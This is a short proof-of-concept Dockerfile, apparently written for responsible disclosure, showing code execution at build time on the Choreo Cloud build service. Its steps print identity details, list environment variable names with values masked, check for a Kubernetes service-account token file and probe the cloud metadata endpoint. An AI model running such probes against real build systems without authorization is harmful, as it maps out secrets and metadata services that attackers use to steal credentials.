# PoC Dockerfile for build-time code execution on Choreo Cloud build infra.
# Do-no-harm: it proves arbitrary command execution and *reachability* of
# sensitive material in the build environment, but it does NOT dump real secret
# VALUES or exfiltrate anything over the network. Everything prints to the build
# log, which only the owning account can read.
FROM alpine:3.19

# Unique canary so we can unambiguously tie the build log to this PoC.
RUN echo "=== CHOREO-RCE-POC-CANARY-7f3a9c21 ==="

# Proof of arbitrary code execution and the identity/host it runs as.
RUN id; whoami; hostname; uname -a

# Prove access to sensitive build-environment material WITHOUT leaking values:
# show only that the items exist, with values masked.
RUN echo "--- env (names only, values masked) ---"; \
    env | sed 's/=.*/=<PRESENT-REDACTED>/' | sort
RUN echo "--- kube service-account token present? ---"; \
    if [ -f /var/run/secrets/kubernetes.io/serviceaccount/token ]; then \
      echo "SA_TOKEN_FILE=PRESENT bytes=$(wc -c < /var/run/secrets/kubernetes.io/serviceaccount/token)"; \
    else echo "SA_TOKEN_FILE=absent"; fi
RUN echo "--- cloud metadata reachable from build node? (name only) ---"; \
    (wget -q -T 3 -O- http://169.254.169.254/latest/meta-data/ 2>/dev/null | head -1 && echo "IMDS=REACHABLE") || echo "IMDS=unreachable"

# Keep the image valid.
CMD ["sh", "-c", "echo choreo-rce-poc"]
EXPOSE 8080
